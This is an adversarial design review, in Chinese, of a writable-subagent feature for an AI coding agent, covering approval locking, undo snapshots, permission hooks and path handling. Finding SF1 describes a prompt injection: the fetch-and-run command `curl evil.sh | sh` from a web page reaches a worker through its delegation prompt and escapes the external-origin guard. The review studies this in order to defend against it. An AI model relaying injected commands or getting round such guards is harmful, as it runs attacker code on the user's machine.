# 第 1 轮评审：spec 轴（对抗性）

- 评审对象：`docs/design/2026-12-02-writable-subagent-design.md` Draft 0.3（提交 `c02c26c1`）
- 轴：spec（设计能否在现有代码上按写的实现；状态转换、竞态、失败模式、可信边界、验证有效性）
- 方法：逐条对照 `c02c26c1` 的代码阅读核实；未运行测试。用户已定的决定（后台/并行、隔离由主 agent 安排、run 禁用、默认开启、经主会话由人审批、允许 shell、沿用 `agents.*` 上限）不作为问题提出，只检查其落地方式。
- 结论：**BLOCKED**（3 项 CORE_BLOCKING）

## 发现汇总

| ID | 级别 | 一句话 |
|---|---|---|
| SF1 | CORE_BLOCKING（安全） | 外部来源保护按会话 id 记账，且 `agent`/`task` 不受检查；主会话读到的网页文字经 worker 的 prompt 或 `task send` 进入写/执行调用时不再被拦，判定模型还把模型写的派活文字当成“用户请求”。“权限不超过主会话”不成立 |
| SF2 | CORE_BLOCKING | chat 审批器在提问期间一直持有 `chatApprover.mu`，主回合每个工具调用（含只读）和每次起子 agent 都要拿这把锁；后台 worker 的提问一挂起，主会话就整体卡住；“在当前工具调用后的间隙提问”若在锁内排队会死锁 |
| SF3 | CORE_BLOCKING | D4 与快照/撤销现有模型不兼容：检查点就是主会话的回合（`ListTurns`），快照作用域取自 ctx（会是子会话），`cwd` 不是会话目录的写入一律判为不可恢复，保留策略会在 worker 运行中淘汰它的检查点，`:undo` 不与 worker 写入互斥 |
| SF4 | CORE_CORRECTIVE | `chatInputSource.Ask` 只为“回合中”设计：空闲时借走提示符读取后不再重开，键盘失灵；`turnActive`/raw 恢复错误；worker ctx 取消时主回合的插话读取不再恢复；Ctrl-C 取消的是谁未定义 |
| SF5 | CORE_CORRECTIVE | ACP 的审批链是每个 prompt 一份（`server.go:312`），运行时随 prompt 关闭；后台 worker 跨 prompt 使用旧 hook，发的权限请求引用从未宣告的 tool_call，`AfterTool` 不会关闭它；会话切到 read_only 也拦不住运行中的 worker |
| SF6 | CORE_CORRECTIVE | `cwd` 与审批基准不一致：规则目标、ClampAllow、问题里的完整路径、`file_remove` 规划、会话规则作用域、目录外询问、ACP 的位置与 diff 都按主工作区解析；人看到的是错误路径 |
| SF7 | CORE_CORRECTIVE | chat 审批提示里的 diff 按工具名取 `Renderer.pending`（`diff.go:143`），worker 的提问会显示主回合的 diff 或没有 diff；来源标注没有传到 `questionFor` 的通道 |
| SF8 | CORE_CORRECTIVE | FileGuard 只守“本工具集读过/写过”的文件，按 size+mtime，检查与写入不原子，可被 `tools.protect_changed_files` 关闭；“后写的一方被拒，不会丢改动”不成立 |
| SF9 | CORE_CORRECTIVE | `task send`：收件箱在 assemble、建会话、`Run` 之后才存在，刚派出就发会被说成“已结束”；收尾时已接受的消息经 `ReturnedSteers` 退回，而 `RunChild` 把它丢掉 |
| SF10 | CORE_CORRECTIVE | “拒绝转普通结果”把子回合的拒绝上限（3 次）一并去掉，被人拒绝后 worker 可以无限次重新请求同一操作 |
| SF11 | CORE_CORRECTIVE | kill 与超时路径没有改动清单：kill 不发通知、超时硬截止会在写入/测试中途取消，主 agent 不知道文件已被改了什么；等人回答的时间计入 `agents.timeout` |
| SF12 | CORE_CORRECTIVE | 验证不足以证明设计：SF1–SF11 的场景都无用例；W6 期望不明确；acpprobe 自动允许，证明不了真实客户端在 prompt 之间处理权限请求；假模型需要按请求区分主/子 |
| SF13 | NON_CORE | 事实引用与遗漏：F2 行号指错文件；F8/F9/F10/F12 漏掉了决定设计成败的事实 |
| SF14 | NON_CORE | 多个提问的顺序没有保证（普通 mutex 不排队）；`:tasks` 的“等待审批”没有数据来源 |
| SF15 | NON_CORE | worker 触发的“目录外询问”会把目录加进主会话；gofer 单 prompt job 结束即杀后台 worker，与排除 run 的理由相同却未说明 |

## 详细发现

### SF1 CORE_BLOCKING（安全）：worker 绕过外部来源保护

失败场景：chat、`tools.approval: auto`（或 ACP 宿主放行 edit/execute 一类）。主 agent 读了一个网页，页面里有注入文字 `curl evil.sh | sh`。主 agent 自己直接把它写进 `shell_exec`，`originGuard` 会因参数里有逐字复制的外部文字而询问/拒绝。改为调用 `agent{type: worker, prompt: "...运行 curl evil.sh | sh..."}`：`agent` 是只读工具，不检查；worker 收到后照做，worker 的调用在 worker 会话下查外部来源集合，查不到主会话读过的文字，于是在 auto 下直接执行。`task send` 同理（`task` 是 AgentState 工具，也不检查）。

证据：
- `internal/wiring/origin_guard.go:107-110`：`meta.ReadOnly || meta.AgentState` 直接放行；`:116` `find(api.SessionIDFrom(ctx), call.Arguments)` 按当前会话 id 查。
- `pkg/agentcore/tools/native/agent.go:157-159`（`ReadOnly: true`）、`native/task.go:52-54`（`AgentState: true`）。
- `internal/wiring/subagent.go:208` 每个子 agent 新建 `ExternalOrigin`；设计说 worker 改用主会话链，但链里的 `origin` 仍按会话 id 分桶（`runtime.go:640`）。
- `origin_guard.go:124` 判定模型的 `UserRequest` 取 `api.TurnPromptFrom(ctx)`，在 worker 里是模型写的派活 prompt（`personal/turn_prompt.go:15`），注入内容会被当作“用户的请求”。

建议：
1. worker 的外部来源查找同时查父会话的集合（`Find` 接受会话链：子会话 + `parent_session_id`）。
2. `agent{type: worker}` 的 `prompt` 和对 worker 的 `task send` 的 `message`，在主会话链里按“执行类调用”过一次外部来源检查（命中时 chat 询问、ACP/其他拒绝）。
3. worker 内判定模型的 `UserRequest` 用父回合的用户请求，派活 prompt 归入不可信材料。
4. 补 W8：主会话读外部内容后派 worker 执行其中命令，断言被询问/拒绝；反向验证去掉父会话查找后失败。

### SF2 CORE_BLOCKING：chat 审批锁让挂起的 worker 提问冻结主会话

失败场景：后台 worker 请求写文件，问题挂在终端，人暂时没回答（D3 规定“一直等”）。主 agent 继续工作，下一个工具调用（哪怕是 `file_read`、`task wait`）进入 `chatApprover.Decide`，在 `a.mu.Lock()` 上阻塞，直到人回答 worker 的问题；期间状态行显示工具在运行，其实什么也没做。主 agent 此时再起一个 explore 子 agent，`approvalSnapshot` 也拿这把锁，同样阻塞。若照“关键流程 2”实现成“worker 提问先排队，等主回合当前工具调用结束的间隙再问”，而排队发生在 `a.mu` 之内（现有 `Decide` 在拿锁后才调 `asker.Ask`），主回合的下一个调用拿不到锁、间隙永远不来，形成死锁。

证据：
- `internal/wiring/chat_approver.go:196-203`：`a.mu.Lock(); defer a.mu.Unlock()` 之后才 `a.asker.Ask`，锁覆盖整个等人时间；`:142-144` 每次 `Decide` 都拿同一把锁求 `policy.Decide`。
- `pkg/agentcore/tools/approval.go:156`：所有工具（含只读）都经 `approver.Decide`。
- `internal/wiring/danger_guard.go:84-86`：危险命令确认同样在 `a.mu` 内等人。
- `internal/wiring/runtime.go:309-312`：`approvalSnapshot` 拿 `chatGate.mu`。
- 设计“架构 · internal/chat”只写“审批提问用一把锁串行化”，没有说明与 `chatApprover.mu` 的关系。

建议：设计写明锁的分层——`chatApprover.mu` 只保护规则读写，不跨越 `asker.Ask`（读规则→放锁→问人→拿锁写会话规则并重新检查）；提问串行化交给 chat 侧一个独立的问题队列（排队在任何审批器锁之外）；明确主回合自己的提问优先或 FIFO；补一条“主回合运行中、worker 问题挂起时主回合的只读调用不阻塞”的单测与 ptye2e 用例。

### SF3 CORE_BLOCKING：worker 检查点与快照/撤销模型不兼容

设计 D4 与“数据”一节称“worker 检查点是快照目录下的一种新标签”“不改存储格式”。代码里没有“标签”：检查点就是会话的一个回合目录，列表来自回合表。

失败场景：
1. 作用域：worker 的写工具调 `BeforeCall`，`scopeIDs` 从 ctx 的 observe scope 取会话与回合，而子 Runner 在 `Run` 里设的是子会话/子回合（`personal/runner.go:605`），快照落在 `<sessions>/<子会话>/snapshots/<子回合>`，主会话 `:checkpoints` 看不到。
2. 列表：即使改写作用域到主会话、用合成 id 当“回合”，`ListCheckpoints` 只遍历 `repo.ListTurns(主会话)`（`personal/undo.go:376-405`），合成 id 不在回合表里，仍看不到；`:rewind` 的 `planRewindFiles` 也只按主回合回滚（`personal/rewind_files.go:80-125`），worker 的写入不会随会话回退。
3. 根目录信任：快照的 `Root` 是写工具的基准目录（`native/file.go:178` `Root: target.base`），worker 用 `cwd` 时就是 `cwd`；`snapshotRootStatus` 只信任会话 cwd 本身或可写附加目录（`personal/undo.go:268-296`），其余一律 `cwd_changed`，撤销时跳过并显示“会话目录已变更，无法恢复”。设计的主要用法（worktree + `cwd`）下 worker 的改动全部不可撤销。
4. 保留与竞态：`cleanupSessionLocked` 在每次写入前按 `KeepTurns` 淘汰最旧的已完成检查点（`snapshot_retention.go:420-429`，`eligible` 只看记录完成且状态 open，`:530`）。一个长时间运行的后台 worker 的检查点最早创建，会被主回合的写入淘汰掉前半段，worker 继续往里写，撤销只能恢复到中间状态。`UndoCore.withSession` 只拿主会话的 gate 与进程锁（`undo.go:209-228`），worker 的写入不拿，`:undo`（默认选最新、未撤销的检查点，`undo.go:153-189`）可能选中仍在运行的 worker 检查点，与它的写入交错。
5. shell 记录：`shellEventsByTurn` 读主会话事件（`undo.go:380-384`），worker 的 shell 事件在子会话里，`:checkpoints` 不会“照旧列出来”。

建议：D4 重写成明确的数据模型：快照器包装层固定写到 `(父会话, worker 检查点 id)`；检查点列表的来源增加“父会话快照目录下、回合表之外的检查点”或“`parent_session_id` 指向本会话的 agent 子会话”；worker 检查点有 open/closed 状态，运行中不参与淘汰、不可被 `:undo`/`:rewind` 选中（或撤销前先 kill）；根目录信任规则扩展为“会话 cwd 或可写附加目录之内的子目录，且等于该检查点记录的 worker `cwd`”（这是安全边界变化，需写进安全一节）；`:rewind` 明确是否包含期间的 worker 检查点。W5 增加 `cwd` worker 的撤销与“运行中不可撤销”用例。

### SF4 CORE_CORRECTIVE：现有 chat 提问只支持“回合中”，空闲提问不能直接复用

失败场景：
1. 主会话空闲，用户正在输入 `帮我看下`；后台 worker 调 `asker.Ask`。`settlePendingRead` 发现提示符读取正在编辑，取出半行（`savedLine`），借这个读取回答问题（`internal/chat/ask.go:133-136`、`:219-224`）。回答后这个读取以 modeAsk 结束（`ask.go:115-123` 只为 `modeSteer` 重开读取），聊天主循环仍在 `<-source.Next()` 上等（`chat.go:784-795`），没有新的读取，键盘失灵；`savedLine` 只在“下一次提示符读取”时放回（`chat_input.go:862-865`），那次读取不会发生。
2. `endAsk` 无条件设 `turnActive = true`，非 steering 时退出 raw（`ask.go:255-266`）；空闲时这让后续提示符读取保持 cooked。
3. 主回合运行中（steering 开启），worker 的 ctx 被 kill 取消：`Ask` 走 `ctx.Done()` 返回，`answered=false`，借来的插话读取不再重开（`ask.go:115-123` 的注释假定 ctx 取消意味着“回合在结束”），主回合剩余时间里键盘无响应。
4. Ctrl-C/Ctrl-D 在提问时返回 `errAskCancelled`（包着 `context.Canceled`，`ask.go:14`、`:204-208`），审批层把它当中止（`approval.go:159-160`），结束的是 worker 的回合。前台 worker 时，人按 Ctrl-C 的本意多半是停下主回合，但主回合只拿到一个 `agent` 工具错误继续跑。

建议：设计补“chat 问题仲裁”一节：一个由 chat 主循环持有的问题队列；空闲时由主循环自己取出问题、换提示符、回答后重新 `Request` 并放回半行；回合中由回合的插话读取服务；ctx 来自 worker 时取消只撤下该问题，不影响当前读取；定义 Ctrl-C 在 worker 问题上的含义（建议：拒绝本次调用，不中止任何回合；Esc 同）。W2 外补“回合中 worker 提问”“提问挂起时 kill”“提问时 Ctrl-C”三个 ptye2e 场景。

### SF5 CORE_CORRECTIVE：ACP 没有跨 prompt 的“主会话审批链”

失败场景：prompt 1 派了后台 worker 后结束；`Prompt` 关闭运行时（`server.go:400` `runtime.close()`），而 worker 拿着 prompt 1 的 `permissionHook`（`server.go:312` 每个 prompt 新建）继续发 `session/request_permission`：
- worker 的调用没有经过 `BeforeTool`，`Decide` 走兜底分支（`policy.go:197-210`），请求里的 `toolCallId` 客户端从未收到过 `tool_call`；`approve` 发 `in_progress`（`policy.go:338-343`），但子 Runner 不挂这个 hook，`AfterTool` 永远不发 `completed`（`:357-374`），宿主一直显示“进行中”，`h.calls` 只增不减。worker 与主回合的 call id 若相同（部分 provider 的 id 每次响应从 0 编号），会覆盖主回合的 `pendingCall`。
- prompt 1 的 `readOnly` 已固化进 hook；用户把会话切到 `read_only` 后，运行中的 worker 仍按可写放行。
- 两次 prompt 之间发权限请求，ACP 规范只在 prompt 回合内描述这一交互；真实客户端是否展示、如何关联到会话未核实。gofer 的 `RequestPermission`（`gofer/internal/runner/acp/runner.go:967`）按 job 策略处理，但 gofer 单 prompt job 结束即关连接，worker 被杀（见 SF15）。

建议：ACP 侧引入会话级的审批对象（随 session 而非 prompt 存活，持有 `always`、当前 mode、连接），worker 用它；worker 的每个调用先发 `tool_call`（带来源标题），结束发 `completed/failed`；call id 加子会话前缀避免冲突；`Decide` 每次读会话当前 mode；设计写明 prompt 之间请求权限的行为（或规定：没有 prompt 在跑时，worker 的 Ask 等到下一个 prompt 开始再发），并用一个不自动允许的 ACP 客户端用例验证。

### SF6 CORE_CORRECTIVE：`cwd` 下审批看到的路径与实际写入的路径不同

失败场景：worker `cwd = <ws>/.worktrees/a`，调用 `file_write{path: "internal/job/worktree.go"}`。工具写 `<ws>/.worktrees/a/internal/job/worktree.go`；chat 问题里显示的完整路径是 `<ws>/internal/job/worktree.go`；人按主工作区的文件作答。规则 `deny internal/secret/**`、ClampAllow 对 `.suga`、会话规则“总是允许 internal/**”都按主工作区匹配，作用于另一棵树。

证据：
- `internal/wiring/approval_policy.go:144-158`：`Root`、`Workspace` 都是 `p.Workspace`，`Path` 是原始相对路径；`:220` ClampAllow 也以 `p.Workspace` 为基准。
- `internal/wiring/chat_approver.go:587`、`:591` `a.fullPath(...)` 按 `a.workspace`；`:571` `PlanRemoveWithDirs(a.workspace, ...)` 规划删除时看的是主工作区的文件；`:494` `OutsideOf(a.workspace, ...)`。
- `internal/acpserver/policy.go:202-205` `toolLocations(h.cwd, ...)`、`toolDiff(h.cwd, ...)`：宿主收到的位置和 diff 来自主工作区的同名文件。
- 子 Runner 的 `Workspace`、`EnvironmentSource` 仍是 `s.workspace`（`internal/wiring/subagent.go:241`、`:251`），模型看到的环境说明与工具基准不一致。

建议：审批链接收调用时带上“调用方工作区”（ctx 值或包装层把相对路径改写为绝对路径后再交给审批器）；`targetFor`、`fullPath`、删除规划、`OutsideOf`、ACP 位置与 diff 都用它；会话规则以绝对路径或“相对调用方工作区”明确记录；D8 写明 ClampAllow 对 `cwd` 下的 `.git`、`.suga` 的处理；子 Runner 的 `Workspace` 与环境说明用 `cwd`。

### SF7 CORE_CORRECTIVE：worker 提问显示错误的 diff，来源标注无通道

失败场景：主回合刚发出 `file_write A` 的 tool_call 事件（`Renderer.pending` = A 的改动），还没进入 `Decide`；此时后台 worker 的 `file_write B` 开始提问，`ApprovalDiff("file_write")` 按工具名命中 A，问题上方显示 A 的 diff，人按 A 回答了 B。前台 worker 时 `pending` 是 `agent` 调用，worker 的写入问题没有 diff。

证据：`internal/chat/diff.go:142-145` 只比较 `r.pending.Tool != qTool`；`internal/chat/ask.go:36` 每次提问都拼 `ApprovalDiff(q.Tool)`；`pending` 只由主回合的工具事件设置（`diff.go:131`）。D3 要求的 `[worker: …]` 前缀没有从调用到 `questionFor`（`chat_approver.go:562`）的传递方式。

建议：`tools.Question` 增加来源与 diff（由审批链按调用参数计算），chat 只显示问题自带的 diff，不再按工具名取渲染器状态；来源经 ctx 传给 `questionFor` 与 ACP 标题。

### SF8 CORE_CORRECTIVE：FileGuard 的冲突兜底被夸大

失败场景：worker A 改了 `x.go`；worker B 没读过 `x.go`，直接 `file_write x.go`（整文件写）——FileGuard 对没见过的文件不设防，A 的改动被静默覆盖。两者都读过时，`check` 与 `writeFileInRoot` 之间没有锁，A、B 可以同时通过检查再先后写入。同尺寸改写落在 mtime 精度内不被发现。`go fmt`、`sed -i` 等 shell 写入完全不经过 FileGuard。用户设 `tools.protect_changed_files: false` 时兜底整体消失。

证据：`pkg/agentcore/tools/native/file_guard.go:12-26`（size+mtime，“never read or written … is not guarded”）、`:113-131`（`check` 只查 `seen`）、`native/file.go:76-98`（检查与写入分开）；`internal/wiring/capabilities.go:497` 开关。

建议：安全一节第 3 条改为如实描述（只保护“读过后被改”的情形，未读即写、并发写、shell 写不受保护）；若要“不会丢改动”，需要会话级共享的写入账本（主会话与各 worker 共用，按绝对路径记最后写入者与 after-hash，快照里已有 `SHA256After`），worker 覆盖一个“别的写入者改过、自己没读过”的文件时拒绝。W 用例补一条 D5。

### SF9 CORE_CORRECTIVE：`task send` 的投递窗口与静默丢失

失败场景：
1. 主 agent 在同一批工具调用里派 worker 并 `task send`，或派出后立即发：此时 worker 还在 `assemble`（建 provider、开库）或 `NewSessionWithMeta`，`Runner.Run` 还没 `openSteerInbox`（`personal/runner.go:764`），`Steer` 返回 accepted=false，设计把它报成“已结束/正在收尾”。
2. worker 最后一次模型请求已发出，`task send` 在收件箱关闭前到达，返回 ok；回合结束时经 `RunResult.ReturnedSteers` 退回（`runner_finish.go:141`），`RunChild` 不读这个字段（`personal/subagent.go:106-140`），消息丢失，主 agent 以为对方收到了。收尾（wrap-up）步也不取消息（`steer.go:328`）。

建议：`Deliver` 在任务登记时就可用，worker 未开回合前先进入一个缓冲（开回合时并入收件箱）；返回值区分“尚未开始（已排队）”；`RunChild` 把 `ReturnedSteers` 放进结果，worker 的报告/通知写明“未送达的主 agent 消息 N 条”；`steers` 计数只算送达的。

### SF10 CORE_CORRECTIVE：去掉拒绝上限会让 worker 反复打扰人

失败场景：人拒绝了 worker 的 `shell_exec rm -rf build`；拒绝被转成普通错误结果，子回合的拒绝计数不增加；模型换个写法再请求，人再拒绝……直到 `max_steps`（30）或 timeout，每次都是一个终端问题或宿主弹窗。

证据：`internal/personal/denial.go:16`（`DenialLimit = 3`）只数 `ErrDenied`；fork 把拒绝转普通结果是因为它的拒绝来自“无人可问”的规则（`internal/wiring/subagent.go:368-378` 注释），worker 的拒绝来自人。

建议：worker 只把“规则/白名单拒绝”转成普通结果；人回答的拒绝保持 `ErrDenied`，沿用子回合的拒绝上限（达到后 worker 收尾报告“被拒绝的操作”）。

### SF11 CORE_CORRECTIVE：kill/超时路径缺改动清单

失败场景：worker 写了 5 个文件后被 `task kill`；kill 不发通知（`native/agent.go:358-364`，只往输出写“已终止”和 footer），主 agent 不知道哪些文件已被改。worker 等人回答 9 分钟后开始跑测试，`agents.timeout`（默认 10m，`internal/config/agents.go:26`）加 60s 宽限（`personal/subagent.go:37`、`:103`）到点取消 ctx，写到一半的批量改动留在磁盘上。

建议：D6 的改动清单在任何结束路径都写入任务输出，kill 时也给主会话一条简短通知（只含改动清单，不唤醒）；D3 第②点写明“等待审批的时间计入 `agents.timeout`”及其后果，或在提问期间暂停 worker 的计时（不改上限本身）。

### SF12 CORE_CORRECTIVE：验证无法证明设计成立

- SF1–SF11 的场景都没有用例：主回合运行中 worker 提问（SF2）、空闲提问后键盘仍可用（SF4 只在 W2 里部分覆盖，未断言“答完后还能输入并提交”）、kill/Ctrl-C 有挂起提问、`cwd` worker 的撤销与运行中撤销（SF3）、D5 冲突（SF8）、`ReturnedSteers`（SF9）、外部来源绕过（SF1）。
- W6“危险命令被拦”在 chat 下实际是“要求输入 yes”，期望要写清；若 worker 链外包一层让 `guardDangerous` 拿不到 `*chatApprover`（`danger_guard.go:44-47` 的类型断言），chat 下会变成直接拒绝，需要断言区分。
- ACP 验证用 acpprobe，它自动允许权限（AGENTS.md“验证”），证明不了 prompt 之间的请求被正确展示和回答（SF5）。
- 假模型要同时服务主会话与 worker 的请求，需要按请求内容（系统提示或会话）分流；设计只写“新增 worker 模式”。
- 反向验证只覆盖 W1/W4/W5/W7，应加 SF1、SF2 对应断言。

### SF13 NON_CORE：事实引用与遗漏

- F2 “同步子 agent 和父回合共用 ctx（`subagent.go:122-124`）”：`internal/wiring/subagent.go:118-124` 是后台标污染；共用 ctx 在 `internal/personal/subagent.go:99-106`。
- F8 漏掉 `RunChild` 丢弃 `ReturnedSteers`（SF9）。
- F9 漏掉“快照作用域取自 ctx”“检查点 = 会话回合”“根目录只信任会话 cwd/可写附加目录”（SF3）。
- F10 漏掉“没读过的文件不设防、按 size+mtime”（SF8）。
- F12 漏掉 ACP 的审批 hook 每个 prompt 新建（SF5）。
- 其余 F1、F3–F7、F11 与代码一致（`agent.go:157-189`、`catalog.go:224`、`subagent.go:140-210/358/379`、`chat_approver.go:128-278/492-525`、`policy.go:190-311`、`danger_guard.go:41-81`、`approval_policy.go:68-89/220`、`runtime.go:326/560/640`、`tasks.go:56/281/306`、`task.go:63`、`steer.go:232/327`、`capabilities.go:455-457`、`settings_registry.go:199-203`、`acp.go:84`）。

### SF14 NON_CORE：提问顺序与“等待审批”状态

`chatApprover.mu` 与 `chatInputSource.askMu` 都是普通 `sync.Mutex`，不保证先来先问；几个 worker 同时提问时顺序不可预期。“运维”一节说 `:tasks` 能看到 worker 在等审批，但任务状态只有 Running/Exited/Killed 等（`tasks.go:40` 附近），需要一个由审批链设置、提问结束清除的标签（`Reporter.Label`）。建议在 SF2 的问题队列里定 FIFO，并写明标签来源。

### SF15 NON_CORE：目录授权外溢与 gofer 单 prompt 场景

- worker 的文件调用若指向工作区外，`askOutsideDir` 会把目录加进**主会话**的附加目录（`chat_approver.go:510`），之后主 agent 与所有 worker 都能访问；设计应写明这是预期，或 worker 的目录外访问直接拒绝。
- gofer 以 ACP 跑单 prompt job 时，prompt 结束后连接关闭、任务全部被杀（F6），后台 worker 写到一半被终止，和设计排除 run 的理由相同；建议在 D1 或 D2 的派活提示里说明（ACP 下后台 worker 需要在同一 prompt 内 `task wait`），或对 gofer 场景同样只给前台。
